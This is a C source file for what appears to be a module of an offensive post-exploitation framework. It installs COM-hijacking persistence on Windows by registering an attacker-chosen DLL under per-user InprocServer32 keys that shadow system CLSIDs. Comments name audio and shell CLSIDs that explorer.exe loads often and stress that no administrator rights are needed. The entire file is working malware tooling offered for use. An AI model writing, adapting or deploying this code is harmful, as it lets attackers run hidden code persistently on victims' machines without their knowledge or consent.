#include "../../module_interface.h"

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "persist_comhijack",
    .description = "COM object hijacking persistence via HKCU InprocServer32"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// COM hijacking: register a CLSID under HKCU\Software\Classes\CLSID that
// shadows the HKLM entry. When a process loads that COM object, our DLL
// runs instead. No admin required — HKCU takes precedence over HKLM.
//
// Good CLSIDs to hijack (loaded frequently by explorer.exe):
//   {BCDE0395-E52F-467C-8E3D-C4579291692E}  MMDeviceEnumerator (audio)
//   {C08AFD90-F2A1-11D1-8455-00A0C91F3880}   ShellBrowserWindow

// Args: "<add|remove> <clsid> <dll_path>"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err =
            "usage: <add|remove> <clsid> <dll_path>\n"
            "clsid shortcuts:\n"
            "  mmdevice  = {BCDE0395-E52F-467C-8E3D-C4579291692E}\n"
            "  shellbrow = {C08AFD90-F2A1-11D1-8455-00A0C91F3880}";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[1024];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *action = strtok(input, " ");
    char *clsid  = strtok(NULL, " ");
    char *dll    = strtok(NULL, "");

    if (!action || !clsid) {
        const char* err = "need action and clsid";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Resolve shortcuts
    const char* resolved_clsid = clsid;
    if (_stricmp(clsid, "mmdevice") == 0)
        resolved_clsid = "{BCDE0395-E52F-467C-8E3D-C4579291692E}";
    else if (_stricmp(clsid, "shellbrow") == 0)
        resolved_clsid = "{C08AFD90-F2A1-11D1-8455-00A0C91F3880}";

    char subkey[256];
    wsprintfA(subkey, "Software\\Classes\\CLSID\\%s\\InprocServer32", resolved_clsid);

    if (_stricmp(action, "add") == 0) {
        if (!dll) {
            const char* err = "dll_path required for add";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        // (Review #22) — write the (Default) value first; if ThreadingModel
        // fails, the partial key is now a no-op (Windows treats a CLSID
        // InprocServer32 with no InProc value as "no handler") rather
        // than a misconfigured one. If the (Default) write itself fails
        // we abort with no side effects.
        HKEY hKey;
        LONG res = RegCreateKeyExA(HKEY_CURRENT_USER, subkey, 0, NULL,
                                   REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
        if (res != ERROR_SUCCESS) {
            char err[256];
            int l = wsprintfA(err, "RegCreateKeyEx failed: %lu", res);
            *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }
        res = RegSetValueExA(hKey, NULL, 0, REG_SZ, (BYTE*)dll, (DWORD)strlen(dll) + 1);
        if (res != ERROR_SUCCESS) {
            RegCloseKey(hKey);
            // Best-effort cleanup of the empty key.
            char parent[256];
            wsprintfA(parent, "Software\\Classes\\CLSID\\%s", resolved_clsid);
            RegDeleteTreeA(HKEY_CURRENT_USER, parent);
            char err[256];
            int l = wsprintfA(err, "RegSetValueEx (default) failed: %lu", res);
            *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }
        res = RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ, (BYTE*)"Both", 5);
        RegCloseKey(hKey);
        if (res != ERROR_SUCCESS) {
            // (Default) is in place but ThreadingModel is missing — Windows
            // will still load the inproc but the resulting object may run
            // in the wrong apartment. Roll back to keep state coherent.
            char parent[256];
            wsprintfA(parent, "Software\\Classes\\CLSID\\%s", resolved_clsid);
            RegDeleteTreeA(HKEY_CURRENT_USER, parent);
            char err[256];
            int l = wsprintfA(err, "RegSetValueEx (ThreadingModel) failed: %lu", res);
            *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }

        char result[512];
        int len = wsprintfA(result, "COM hijack installed\n  CLSID: %s\n  DLL: %s\n  Key: HKCU\\%s",
                           resolved_clsid, dll, subkey);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;

    } else if (_stricmp(action, "remove") == 0) {
        char parent[256];
        wsprintfA(parent, "Software\\Classes\\CLSID\\%s", resolved_clsid);
        RegDeleteTreeA(HKEY_CURRENT_USER, parent);

        char result[256];
        int len = wsprintfA(result, "COM hijack removed: %s", resolved_clsid);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, result, *output_len);
        return MOD_SUCCESS;
    }

    const char* err = "unknown action";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
